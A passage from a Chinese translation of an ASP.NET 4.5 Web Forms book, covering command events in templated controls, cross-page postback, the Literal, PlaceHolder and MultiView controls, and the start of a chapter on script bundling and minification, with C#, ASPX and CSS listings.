            writer.RenderBeginTag(HtmlTextWriterTag.Div);
            RenderChildren(writer);
            writer.RenderEndTag();
        }
    }

    public class TemplateItem : Control, IDataItemContainer
    {
        public object DataItem { get; set; }
        public int DataItemIndex { get; set; }
        public int DisplayIndex
        {
            get { return DataItemIndex; }
        }
    }
}
```

`Counter` 控件派生自 `CompositeControl` 类，当您想要创建包含其他控件的控件时，可以使用这个基类。（还有一个密切相关的类叫做 `CompositeDataBoundControl`，它结合了对控件的支持以及我们在第 35 章中描述的数据绑定功能。）

`Counter` 控件定义了一个名为 `UITemplate` 的模板，我们将使用它来包含一些丰富的 UI 控件。我们需要将控件类派生自 `CompositeControl`，以便由丰富 UI 控件发出的事件能够冒泡到控件类本身。我们重写 `CreateChildControls` 方法来实例化模板并将其添加到 `Controls` 集合中。我们通过在 `RenderContents` 方法中调用 `RenderChildren` 方法来呈现嵌套控件的内容。

`Counter` 控件使用控件状态来存储一个 `int` 值，该值会根据模板中定义的控件发出的事件而递增或递减。丰富 UI 控件的事件会*冒泡*，这意味着它们会在控件层次结构中向上传递，直到某个控件能够处理该事件。控件通过重写 `OnBubbleEvent` 方法来接收正在冒泡的事件，如果事件可以被处理且不应再进一步冒泡，则返回 `true`；如果事件应继续冒泡，则返回 `false`。以下是 `Control` 类的 `OnBubbleEvent` 方法的初始实现：

```csharp
...
protected override bool OnBubbleEvent(object source, EventArgs args)
{
    Button eventSource = source as Button;
    string action = eventSource == null ? string.Empty : eventSource.Text;
    if (action == "Up")
    {
        counterValue++;
        return true;
    }
    else if (action == "Down")
    {
        counterValue--;
        return true;
    }
    else
    {
        return false;
    }
}
...
```

问题在于我们对模板的内容做出了假设。我们检查事件是否来自 `Button` 控件，如果是，则使用 `Text` 属性来确定是应该递增还是递减计数器值。我们创建了一个名为 `Commands.aspx` 的 Web 表单，并在其中应用了 `Counter` 控件，如清单 38-6 所示。

***清单 38-6***. `Commands.aspx` 文件的内容

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Commands.aspx.cs" Inherits="OtherControls.Commands" %>

<%@ Register TagPrefix="CC" Assembly="OtherControls" Namespace="OtherControls" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <CC:Counter id="counter" runat="server">
            <UITemplate>
                <asp:Button Text="Up" runat="server" />
                <asp:Button Text="Down" runat="server" />
            </UITemplate>
        </CC:Counter>
    </form>
</body>
</html>
```

这可以工作——您可以启动控件并使用 `Up` 和 `Down` 按钮来更改计数器的值——但这违背了使用模板的初衷，因为 `Counter` 控件对其接收的事件的来源和性质所做的假设决定了模板的内容。我们无法更改模板中使用的丰富 UI 控件的类型（因为 `Counter` 控件期望事件来自 `Button`），也无法更改 `Button` 控件显示的文本（因为 `Counter` 控件使用文本来确定如何处理 `int` 值）。

解决方案是在声明丰富 UI 时使用 `CommandName` 和 `CommandArgument` 属性来指定模板中控件的用途。这将丰富 UI 控件的类型和内容与其要执行的操作分离开来。对于具有许多功能的复杂控件，`CommandName` 属性用于指示操作的广泛类别，而 `CommandArgument` 用于指定细节。对于简单的控件，我们可以仅使用 `CommandName` 属性来区分操作，如清单 38-7 所示。

***清单 38-7***. 在 `Commands.aspx` 文件中应用命令模式

```aspx
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Commands.aspx.cs" Inherits="OtherControls.Commands" %>

<%@ Register TagPrefix="CC" Assembly="OtherControls" Namespace="OtherControls" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <CC:Counter id="counter" runat="server">
            <UITemplate>
                <div>
                    <asp:Button CommandName="Up" Text="Up" runat="server" />
                    <asp:Button CommandName="Down" Text="Down" runat="server" />
                </div>
                <div>
                    <asp:LinkButton CommandName="Up" Text="Increment" runat="server" />
                    <asp:LinkButton CommandName="Down" Text="Decrement" runat="server" />
                </div>
            </UITemplate>
        </CC:Counter>
    </form>
</body>
</html>
```

我们为 `Button` 控件添加了 `CommandName` 属性，并扩展了模板，添加了一对具有相同 `CommandName` 值但显示不同文本的 `LinkButtons`。



通过定义控件在`CommandName`属性中表示的操作，我们能够使`LinkButton`控件与`Button`控件等效，尽管它们是不同的控件类型，并且向用户显示不同的文本值。实现命令模式的丰富 UI 控件将导致容器控件中的`OnBubbleEvent`方法传递一个`CommandEventArgs`对象，该对象定义了`CommandName`和`CommandArgument`属性。您可以在清单 38-8 中看到我们如何在`Counter`控件的`OnBubbleEvent`方法中使用此对象来支持命令模式。

**清单 38-8**. 在`Counter.cs`文件中接收命令事件

```
...
protected override bool OnBubbleEvent(object source, EventArgs args) {
    CommandEventArgs commandArgs = args as CommandEventArgs;
    string action = commandArgs == null ? string.Empty : commandArgs.CommandName;
    if (action == "Up") {
        counterValue++;
        return true;
    } else if (action == "Down") {
        counterValue--;
        return true;
    } else {
        return false;
    }
}
...
```

我们通过`CommandEventArgs.CommandName`属性来确定用户想要做什么，而不是查找特定的控件类型并读取`Text`属性。您可以通过启动应用程序，请求`Commands.aspx` Web 表单，并单击浏览器显示的按钮或链接来查看结果，如图 38-2 所示。`Up`按钮和`Increment`链接执行相同的功能，`Down`按钮和`Decrement`链接也是如此。

![9781430242543_Fig38-02.jpg](img/9781430242543_Fig38-02.jpg)

**图 38-2**. 在模板中使用控件的命令模式

![image](img/sq.jpg) **提示** 如果您在数据控件的模板中使用丰富 UI 控件，可以通过处理`ItemCommand`事件来接收命令事件，该事件会传递数据控件的`OnBubbleEvent`方法接收到的`CommandEventArgs`对象。我们将在本章末尾向您展示其工作原理。

### 理解跨页回发

在第 30 章中，我们解释了 Web 表单只能包含一个服务器端`form`元素。这带来的副作用是，很难创建点击元素时将表单数据发布到不同位置的 Web 表单（例如，一个跨多个 Web 表单拆分的多步骤注册过程，需要`Next`和`Previous`按钮在不丢弃用户数据的情况下工作）。

作为一种变通方法，提交表单的丰富 UI 控件（这些控件实现了`IButtonControl`接口，包括`Button`和`LinkButton`）支持*跨页回发*，其中`PostBackUrl`属性用于指定表单数据应发布到的位置。为了演示其工作原理，我们创建了一个名为`FormOne.aspx`的 Web 表单，您可以在清单 38-9 中看到它。

**清单 38-9**. `FormOne.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="FormOne.aspx.cs" Inherits="OtherControls.FormOne" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px; }</style>
</head>
<body>
    <form id="form1" runat="server">
    <div>Enter your name: <input id="nameValue" runat="server" /></div>
    <asp:Button Text="Submit" PostBackUrl="/FormTwo.aspx" runat="server"/>
    </form>
</body>
</html>
```

此 Web 表单包含一个`Button`控件，其`PostBackUrl`属性已设置，以便将表单发布到`FormTwo.aspx` Web 表单。您可以在清单 38-10 中看到`FormOne.aspx` Web 表单的代码隐藏类。

**清单 38-10**. `FormOne.aspx.cs`文件的内容

```
namespace OtherControls {
    public partial class FormOne : System.Web.UI.Page {

        public string Name {
            get {
                return nameValue.Value;
            }
        }
    }
}
```

我们定义了一个名为`Name`的`public`属性，它返回我们在 Web 表单中定义的服务器端`input`元素的`Value`属性。设置`PostBackUrl`属性会导致`Button`控件向响应中添加与我们在本章前面介绍`LinkButton`时展示的相同的`script`元素。`script`元素中的代码由添加到`Button`控件生成的`input`元素的内联事件处理程序调用，如下所示：

```
<input type="submit" name="ctl02" value="Submit"
    onclick="javascript:WebForm_DoPostBackWithOptions(new WebForm_PostBackOptions(
        &quot;ctl02&quot;, &quot;&quot;, false, &quot;&quot;,&quot;/FormTwo.aspx&quot;,
            false, false))" />
```

在清单 38-11 中，您可以看到`FormTwo.aspx`文件的内容，我们将其创建为跨页回发的目标。

**清单 38-11**. `FormTwo.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="FormTwo.aspx.cs" Inherits="OtherControls.FormTwo" %>

<!DOCTYPE html>

<%@ PreviousPageType VirtualPath="~/FormOne.aspx" %>

<!DOCTYPE html>
<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px; }</style>
</head>
<body>
    <form id="form1" runat="server">
    <div>
        Your name is: <%: PreviousPage.Name %>
    </div>
    <asp:Button Text="Back" PostBackUrl="/FormOne.aspx" runat="server"/>
    </form>
</body>
</html>
```

我们使用了`PreviousPageType`指令，它允许我们指定跨页回发将源自的 Web 表单。这使我们能够通过`PreviousPage`属性访问源 Web 表单代码隐藏类的属性和方法，该属性由`Page`类定义。我们在代码块中使用`PreviousPage`属性来获取我们在`FormOne.aspx.cs`文件中定义的`Name`属性的值。`FormTwo.aspx` Web 表单包含一个`Button`控件，其`PostBackUrl`属性将浏览器返回到原始 Web 表单。

您可以通过启动应用程序并请求`FormOne.aspx` Web 表单来查看跨页回发的效果。在文本字段中输入一个值，然后单击按钮。您的表单数据将被提交到`FormTwo.aspx` Web 表单，该表单读取`Name`属性的值并通过代码块显示它，如图 38-3 所示。

![9781430242543_Fig38-03.jpg](img/9781430242543_Fig38-03.jpg)

**图 38-3**. 执行跨页回发

跨页回发比看起来更复杂。表单数据被发送回服务器，并由原始 Web 表单处理，以便属性和控件可供`PostBackUrl`属性值所指向的 Web 表单使用。然后执行`PostBackUrl`属性值以生成结果。这类似于我们在第 17 章中向您展示的请求执行技术。如果没有这个额外的步骤，`PreviousPage`属性将无法工作，我们将不得不在`FormTwo.aspx` Web 表单的代码隐藏类中解析来自`FormOne.aspx`中 HTML 元素的表单值。

![image](img/sq.jpg) **提示** 我们不经常使用跨页回发，因为我们更愿意应用我们在第 34 章中展示的模型绑定技术来处理每个 Web 表单中的表单数据，从而避免仅仅为了准备属性和控件值而实例化 Web 表单。



### 使用零散控件

有些控件并不完全符合我们用来描述 ASP.NET 控件的分类标准，但它们仍然非常实用。为了完成对 ASP.NET 框架所提供控件的介绍，我们将在本节中对其进行说明。这些控件用途各异，但有一个共同特点：它们不会为其内容生成容器 HTML 元素。

### 使用 Literal 控件

你最常见到 `Literal` 控件用于显示应用程序设置，此时会使用属性代码块来设置 `Text` 属性的值。我们在第 27 章中解释了应用程序设置的工作原理，并在第 12 章中演示了属性代码块的使用方法，最终在 Web Form 中会得到如下所示的元素：

```
<asp:Literal Text="<%$ AppSettings: cityMessage %>" runat="server" />
```

`Literal` 控件的真正价值在于，当你需要在不允许插入 HTML 元素的位置以编程方式设置内容时，可以使用它。为了演示这一点，我们创建了 Web Form `LiteralDemo.aspx`，如清单 38-12 所示。

***清单 38-12***. LiteralDemo.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="LiteralDemo.aspx.cs" Inherits="OtherControls.LiteralDemo" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
        div.message {
            color: <asp:Literal ID="colorLiteral" Text="red" runat="server" />;
        }
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div class="message">
            此文本的颜色由 Literal 控件设置
        </div>
        <div>
            输入颜色：
            <input id="colorInput" runat="server" />
            <button type="submit">提交</button>
        </div>
    </form>
</body>
</html>
```

在此 Web Form 中，我们使用了一个 `LiteralControl` 来定义 `style` 元素中 CSS `color` 属性的值。我们还添加了一个服务器端 `input` 元素，用于通过 `Literal` 控件更改颜色属性的值。你可以在清单 38-13 中看到具体实现方式，该清单展示了 `LiteralDemo.aspx.cs` 文件的内容。

![image](img/sq.jpg) **提示** Visual Studio 会将 `head` 元素中的 `Literal` 控件标记为问题标记，但你可以忽略这些警告。

***清单 38-13***. LiteralDemo.aspx.cs 文件的内容

```
using System;

namespace OtherControls {
    public partial class LiteralDemo : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack && colorInput.Value != string.Empty) {
                colorLiteral.Text = colorInput.Value;
            }
        }
    }
}
```

要查看 `Literal` 控件的效果，请启动应用程序并请求 `LiteralDemo.aspx` Web Form。由 `Literal` 控件设置的 CSS 属性所定义的文本颜色为红色。在 `input` 元素中输入一个有效的 CSS 颜色（例如 `green`），然后点击 `Button`。文本颜色将更新以反映新值。你可以通过查看浏览器显示的源 HTML 来查看 `Literal` 控件生成的输出：

```
...
<style>
    div { margin-bottom: 10px;}
    div.message {
        color: green;
    }
</style>
...
```

我们无法使用其他任何控件实现此效果，因为它们都会生成 HTML 元素来包含其内容。

我们*可以*使用代码块实现类似效果，但请在 `input` 元素中不输入任何文本的情况下提交表单，以查看 `Literal` 控件与代码块的区别。文本颜色会保持为你最近设置的值，而不是像 Web Form 声明中 `Text` 属性定义的那样默认为红色。这是因为 `Literal` 是一个控件，它使用视图状态来存储其内容。

我们认为代码块是从代码隐藏类中提取数据到响应中，而 `Literal` 控件则允许代码隐藏类推送数据。这在无法使用代码块的自定义服务器控件中非常有用。

### 使用 PlaceHolder 控件

`PlaceHolder` 控件允许你定义标记和控件的区域，这些区域仅在 `Visible` 属性设置为 `true` 时才包含在响应中。这是一种在不需在代码隐藏文件中生成 HTML 的情况下有条件地定义内容的有用方法。为了演示，我们创建了 `PlaceHolderDemo.aspx` Web Form，其内容如清单 38-14 所示。

***清单 38-14***. PlaceHolderDemo.aspx 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="PlaceHolderDemo.aspx.cs" Inherits="OtherControls.PlaceHolderDemo" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            显示占位符内容：
            <input id="show" type="checkbox" runat="server" />
            <button type="submit">提交</button>
        </div>
        <asp:PlaceHolder ID="ph" runat="server">
            <div>
                这是占位符中的内容
                <div>
                    <button type="submit">另一个提交按钮</button>
                    <asp:LinkButton Text="一个丰富的 UI 控件" runat="server" />
                </div>
            </div>
        </asp:PlaceHolder>
    </form>
</body>
</html>
```

我们创建了一个 `PlaceHolder`，其中包含文字内容、服务器端 HTML 和丰富 UI 控件的混合体，只是为了演示你可以包含任何你需要的内容。我们还创建了一个服务器端复选框，在代码隐藏类中使用它来设置 `PlaceHolder` 控件的 `Visible` 属性值，如清单 38-15 所示。

***清单 38-15***. PlaceHolderDemo.aspx.cs 文件的内容

```
using System;

namespace OtherControls {
    public partial class PlaceHolderDemo : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            ph.Visible = show.Checked;
        }
    }
}
```

你可以通过启动应用程序并请求 `PlaceHolderDemo.aspx` Web Form 来查看效果。使用复选框设置 `PlaceHolder` 控件中元素的可见性，然后点击 `Submit` 按钮提交表单，以包含或排除这些元素，如图 38-4 所示。与本节中的其他控件一样，`PlaceHolder` 控件不会为其内容呈现容器元素。

![9781430242543_Fig38-04.jpg](img/9781430242543_Fig38-04.jpg)

图 38-4. 使用 PlaceHolder 控件包含或排除元素

![image](img/sq.jpg) **提示** `Visible` 属性的名称具有误导性。当属性值为 `false` 时，元素和控件根本不会包含在响应中，而不是像你可能认为的那样通过 CSS 隐藏。

### 使用 MultiView 控件

`MultiView` 控件定义了多个内容区域，其中始终只有一个区域可见。



在 Listing 38-16 中，你可以看到我们创建的`MultiViewDemo.aspx`Web 表单的内容，该表单用于演示此控件。

**Listing 38-16**. `MultiViewDemo.aspx`Web 表单的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="MultiViewDemo.aspx.cs" Inherits="OtherControls.MultiViewDemo" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px; } </style>
</head>
<body>
    <form id="form1" runat="server">
        <asp:MultiView ID="mView" runat="server">
            <asp:View ID="firstView" runat="server">
                <div>This is the first view</div>
            </asp:View>
            <asp:View ID="secondView" runat="server">
                <div>This is the second view</div>
            </asp:View>
            <asp:View ID="thirdView" runat="server">
                <div>This is the third view</div>
            </asp:View>
        </asp:MultiView>
        <div>
            Select view:
            <select id="nameSelect" runat="server">
                <option value="0" selected="selected">First View</option>
                <option value="1">Second View</option>
                <option value="2">Third View</option>
            </select>
            <button type="submit">Submit</button>
        </div>
    </form>
</body>
</html>
```

此 Web 表单包含一个`MultiView`控件，该控件有三个内容区域，每个区域都包含在一个`View`控件中。通过`ActiveViewIndex`属性，根据其索引指定哪个`View`的内容包含在发送给客户端的响应中。你可以在 Listing 38-17 中看到我们如何使用添加到 Web 表单中的服务器端`select`元素来控制活动视图，该列表展示了代码隐藏类。

**Listing 38-17**. `MultiViewDemo.aspx.cs`代码隐藏文件的内容

```
using System;

namespace OtherControls {
    public partial class MultiViewDemo : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            mView.ActiveViewIndex = nameSelect.SelectedIndex;
        }
    }
}
```

![image](img/sq.jpg) **提示** 你也可以通过将`View`对象传递给`MultiView.SetActiveView`方法来设置活动视图。

你可以通过启动应用程序并请求`MultiViewDemo.aspx`Web 表单来查看`MultiView`控件的工作方式。使用`select`元素选择要显示其内容的`View`。单击`Submit`按钮更新 Web 表单中的内容，如图 Figure 38-5 所示。

![9781430242543_Fig38-05.jpg](img/9781430242543_Fig38-05.jpg)

Figure 38-5. 使用`MultiView`控件呈现一组视图中的一个

### 综合运用

为了结束本章，我们将演示如何处理由数据控件生成的 Rich UI 控件发出的命令事件。这是一个简单的技术，但如果你开始使用我们在第 36 章和第 37 章中描述的数据控件，几乎肯定需要用到它。在 Listing 38-18 中，你可以看到我们创建的名为`RepeaterCommands.aspx`的 Web 表单的内容。

**Listing 38-18**. `RepeaterCommands.aspx`文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="RepeaterCommands.aspx.cs" Inherits="OtherControls.RepeaterCommands" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
        table, th, td {
            border: thin solid black;
            border-collapse: collapse;
            padding: 5px;
        }
    </style>
</head>
<body>
    <form id="form1" runat="server">
    <div>
        Selected value: <span id="selectedValue" runat="server">None</span>
    </div>
    <div>
        <asp:Repeater ID="rep" ItemType="System.String"
                SelectMethod="GetData" runat="server">
            <HeaderTemplate>
                <table>
                    <tr><th>Value</th><th>Select</th></tr>
            </HeaderTemplate>
            <ItemTemplate>
                <tr>
                    <td><%# Item %></td>
                    <td>
                        <asp:LinkButton runat="server"
                          Text="Select" CommandName="Select"
                          CommandArgument="<%# Item %>" />
                    </td>
                </tr>
            </ItemTemplate>
            <FooterTemplate>
                </table>
            </FooterTemplate>
        </asp:Repeater>
    </div>
    </form>
</body>
</html>
```

此 Web 表单包含一个`Repeater`元素，该元素生成一个表格，表格中的每一行对应从代码隐藏文件中的`GetData`数据方法获取的每个`string`值。`ItemTemplate`包含一个`LinkButton`控件，该控件将为每个数据值实例化，我们将使用它来选择要由服务器端`span`元素显示的值。我们将`CommandName`设置为`Select`，并使用单向数据绑定来指定数据值。你可以在 Listing 38-19 中看到我们如何定义数据方法以及如何处理命令事件，该列表展示了代码隐藏文件。

**Listing 38-19**. `RepeaterCommands.aspx.cs`文件的内容

```
using System;
using System.Collections.Generic;

namespace OtherControls {
    public partial class RepeaterCommands : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            rep.ItemCommand += (src, args) => {
                if (args.CommandName == "Select") {
                    selectedValue.InnerText = args.CommandArgument.ToString();
                }
            };
        }

        public IEnumerable<string> GetData() {
            return new string[] { "Red", "Green", "Blue", "Black", "White" };
        }
    }
}
```

我们处理由`Repeater`控件定义的`ItemCommand`事件，当单击我们在模板中定义的某个`LinkButton`控件时，将触发该事件。我们检查`CommandName`属性的值，如果它是`Select`，则使用`CommandArgument`属性的值来设置`span`元素的内容。你可以通过启动应用程序，请求`RepeaterCommands.aspx`Web 表单，并单击表格中的`Select`链接来查看效果，如图 Figure 38-6 所示。

![9781430242543_Fig38-06.jpg](img/9781430242543_Fig38-06.jpg)

Figure 38-6. 处理在模板中实例化的 Rich UI 控件的命令

![image](img/sq.jpg) **提示** 在此示例中，我们不需要添加提交按钮来提交表单，因为`LinkButton`控件会向响应中添加 JavaScript 来自动执行此操作，正如我们本章前面所述。

### 总结

我们通过展示 Rich UI 控件的工作方式，并描述一些可能有用但无法整齐归入其他控件章节的控件，结束了我们对 ASP.NET 控件的介绍以及本书的这一部分。我们已经非常清楚地表达了对 Rich UI 控件的看法，但如果你决定使用它们，请务必了解它们生成的 HTML 和 JavaScript 及其对用户体验的影响。



### 排版后的文本

在开发针对移动设备的 Web 应用程序时需格外小心，因为移动浏览器对标准的遵循程度可能低于桌面浏览器的预期。在本书的第 4 部分中，我们将介绍 ASP.NET 框架中支持客户端开发的功能。

# 第 4 部分：客户端开发

在本部分中，我们将解释 ASP.NET 为支持客户端开发而提供的设施，其中许多功能是 ASP.NET 4.5 中新增的。我们将解释用于管理脚本和样式表的捆绑功能，向您展示如何使用 Web API 功能创建 Web 服务，并演示如何使用模型绑定来驱动客户端表单数据验证。最后，我们将向您展示 ASP.NET 如何识别移动设备并向其提供定制化内容，以此作为本书的结尾。

## 第 39 章：管理脚本和样式

在本章中，我们将向您展示 ASP.NET 的*捆绑*功能是如何工作的。此功能是 ASP.NET 4.5 中新增的，它可以简化应用程序所使用的脚本文件和样式表的管理和维护。捆绑功能还可用于优化浏览器为获取脚本文件和样式表而必须发出的请求，我们将对此进行详细解释。

### 准备示例项目

对于本章，我们使用 Visual Studio 的 `ASP.NET 空 Web 应用程序` 项目模板创建了一个名为 `ClientDev` 的新项目。本章需要一些 NuGet 包，因此请从 Visual Studio 的 `项目` 菜单中选择 `管理 NuGet 包`，然后从 `联机` 部分找到并安装以下包：

*   `jQuery UI（组合库）`
*   `jQuery`
*   `Microsoft ASP.NET Web Optimization Framework`

jQuery 和 jQuery UI 包是 JavaScript 库——我们在第 4 章中介绍了 jQuery，而 jQuery UI 是一个依赖于 jQuery 的用户界面库。最后一个包安装了我们在本章中描述的 ASP.NET 捆绑功能。本章我们还需要一些样式表。在清单 39-1 中，您可以看到 `MainStyles.css` 文件的内容。

***清单 39-1***。`MainStyles.css` 文件的内容

```
div {
    margin-bottom: 10px;
    width: 100%;
    text-align: center;
}

span.message {
    font-family: Arial, sans-serif;
}
```

在清单 39-2 中，您可以看到 `ErrorStyles.css` 文件的内容。

***清单 39-2***。`ErrorStyles.css` 文件的内容

```
span.error {
    color: red;
}
```

最后，我们创建了一个名为 `Default.aspx` 的 Web 窗体，您可以在清单 39-3 中看到其内容。

***清单 39-3***。`Default.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="ClientDev.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="MainStyles.css" />
    <link rel="stylesheet" href="ErrorStyles.css" />
    <link rel="stylesheet" href="Content/themes/base/jquery-ui.css" />
    <script src="Scripts/jquery-1.8.2.js"></script>
    <script src="Scripts/jquery-ui-1.10.2.js"></script>
    <script>
        $(document).ready(function () {
            $('input[type=submit]').button();
        });
    </script>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <input type="submit" name="color" value="Red" />
            <input type="submit" name="color" value="Green" />
            <input type="submit" name="color" value="Blue" />
        </div>
        <div>
            <span class="message">
                Selected Color:
                <span id="selectedValue" runat="server">
                    <span class="error">No selection has been made</span>
                </span>
            </span>
        </div>
    </form>
</body>
</html>
```

此 Web 窗体包含三个 `input` 元素，我们对其应用了 jQuery UI 的 `Button` 小部件，从而改变了它们的外观。我们还包含了一个服务器端 `span` 元素，用于显示关于哪个 `button` 已被点击的消息。

> **注意：** jQuery UI 是一个丰富且有用的 UI 工具包，我们经常使用它，并建议您也了解一下。我们在本章中使用它是因为我们想讨论 JavaScript 库的依赖关系，但不会描述其用法或功能。如果您想了解更多信息，请参阅 Adam 的 *Pro jQuery* 一书，该书同样由 Apress 出版。

在清单 39-4 中，您可以看到我们如何在代码隐藏类中设置服务器端 `span` 元素的值。

***清单 39-4***。`Default.aspx.cs` 文件的内容

```
using System;

namespace ClientDev
{
    public partial class Default : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {
            string selectedColor;
            if (IsPostBack && (selectedColor = Request.Form["color"]) != null) {
                selectedValue.InnerText = selectedColor;
            }
        }
    }
}
```

对于本章，我们更关注 `head` 元素而非 `body` 元素，因为 `head` 元素包含了我们的 Web 窗体所需的 `link` 和 `script` 元素。`link` 元素导入了 jQuery UI 所需的 CSS 样式表以及我们之前创建的样式表。前两个 `script` 元素加载了 jQuery 和 jQuery UI 库，最后一个 `script` 元素包含了我们的自定义代码，用于选择 `input` 元素并应用 jQuery UI 的 Button 小部件。您可以通过启动应用程序（`Default.aspx` Web 窗体将自动加载）并点击按钮来查看整体效果，如图 39-1 所示。

![9781430242543_Fig39-01.jpg](img/9781430242543_Fig39-01.jpg)

图 39-1。使用 `Default.aspx` Web 窗体选择颜色

### 理解脚本管理问题

`Default.aspx` Web 窗体虽然简单，但它展示了一个 Web 应用程序中的常见问题：管理 JavaScript 文件的需求。JavaScript 库开发领域充满活力且日新月异，一个实际项目可能依赖于数十个不同的库，这些库都以不同的速度进行更新和发布。有些库（如 jQuery）非常流行，以至于其他库都依赖于它们——您可以在示例中看到这一点，其中 jQuery UI 依赖于 jQuery。NuGet 可以帮助管理包依赖关系，但在管理 Web 窗体中的 `script` 元素时，我们面临三个问题。

#### 管理 JavaScript 文件版本

第一个问题是维护 `script` 元素，以便我们从 `Scripts` 文件夹中加载正确的文件。您可以在 `Default.aspx` Web 窗体的 `head` 元素中看到这个问题，其中 `script` 元素引用了特定版本的 jQuery 和 jQuery UI 文件：

```
...
<script src="Scripts/jquery-1.8.2.js"></script>
<script src="Scripts/jquery-ui-1.10.2.js"></script>
...
```

我们使用的是 jQuery 1.8.2 版本和 jQuery UI 1.10.2 版本。您可能会拥有这些库的不同版本（两者都经常更新），并且文件名也会不同。



当你更新所使用的 JavaScript 库的版本时（无论是手动更新还是通过 NuGet 更新），你需要找到所有相关的`script`元素，并更新其`src`属性以指向新的文件名，这是一项耗时且容易出错的任务。

![image](img/sq.jpg) **提示** 有些人试图通过移除项目中 JavaScript 文件中的版本号来避免这个问题。这解决了`src`属性的问题，但会给 NuGet 带来麻烦，因为它不知道如何处理重命名的文件。

### 管理库依赖关系

如果你正在开发一个具有一定复杂度的 Web 应用程序，你必须注意 Web Forms 中`script`元素定义的顺序。顺序很重要，因为`script`元素必须按照库之间的依赖关系来定义。在我们的示例中，我们使用了依赖于 jQuery 的 jQuery UI。这意味着加载`Scripts/jquery-1.8.2.js`文件的`script`元素*必须*出现在加载`Scripts/jquery-ui-1.10.2.js`文件的`script`元素之前；否则，jQuery UI 将无法正常工作。

![image](img/sq.jpg) **提示** 如果你颠倒了`script`元素的顺序，你会看到一个错误，报告“jQuery is undefined”，这明确表明你遇到了顺序问题。JavaScript 缺乏合理的依赖管理系统，因此像 jQuery UI 这样的库只是假设 jQuery 库已被加载，并调用`jQuery`函数（因此出现错误）。有一种名为*异步模块定义*的解决方案正在获得支持，但它尚未达到被所有流行 JavaScript 库支持的程度。你可以在 Adam 的 *Pro JavaScript for Web Apps* 一书中了解更多关于 JavaScript 依赖关系的复杂性，该书也由 Apress 出版。

### 管理代码压缩

大多数 JavaScript 库包含两个文件。第一个是未压缩的版本，易于阅读，你可以用它来调试客户端代码问题。另一个文件是经过压缩（或*缩小*）的，以减小体积。它并不是通常意义上的压缩，而是移除了所有空白字符，并将有意义的变量名和函数名替换为简短的字母数字名称。

惯例是压缩后的文件名中包含`.min`。你可以在示例项目的`Scripts`文件夹中看到 jQuery 和 jQuery UI 文件的这种情况，如表 39-1 所述。

表 39-1. Scripts 文件夹中的未压缩和压缩文件

| 库 | 未压缩文件 | 压缩文件 |
| --- | --- | --- |
| jQuery | `jquery-1.8.2.js` | `jquery-1.8.2.min.js` |
| jQuery UI | `jquery-ui-1.10.2.js` | `jquery-ui-1.20.2.min.js` |

压缩的效果可能非常显著。例如，未压缩的 jQuery 文件大小为 261KB，而压缩后的版本仅为 92KB。为了节省几个字节而费这么大劲似乎有些小题大做，但是当你每小时向成千上万的客户端交付相同的 JavaScript 时，节省的带宽就变得很有价值——这不仅有助于降低托管应用程序的成本，还意味着浏览器可以更快地加载 JavaScript 并向用户展示应用程序（用户是出了名的没耐心）。

这是一个脚本管理问题，因为我们希望在开发过程中使用 JavaScript 文件的未压缩版本。我们还希望更改`script`元素的`src`属性，以便在最终测试和部署时使用压缩版本——这需要在所有使用 JavaScript 文件的地方进行。当然，这又是一项耗时且容易出错的任务。

### 使用捆绑包

*捆绑包*功能是 ASP.NET 4.5 的新特性，它有助于管理我们在上一节中描述的问题。

捆绑包是一组我们视为单个单元的文件，它会自动处理文件版本以及在文件的未压缩版本和压缩版本之间切换。在本章的这一部分，我们将向你展示如何设置和配置捆绑包，并解释它们的工作原理。

#### 为捆绑包准备项目

捆绑包在应用程序首次启动时进行配置，因此我们遵循第 23 章中描述的 URL 路由约定。我们首先向项目添加一个`App_Start`文件夹，并在其中创建一个名为`BundleConfig.cs`的类文件。你可以在清单 39-5 中看到`BundleConfig.cs`文件的内容。

***清单 39-5***。`App_Start/BundleConfig.cs`文件的内容

```csharp
using System.Web;
using System.Web.Optimization;
using System.Web.UI;

namespace ClientDev {
    public class BundleConfig {

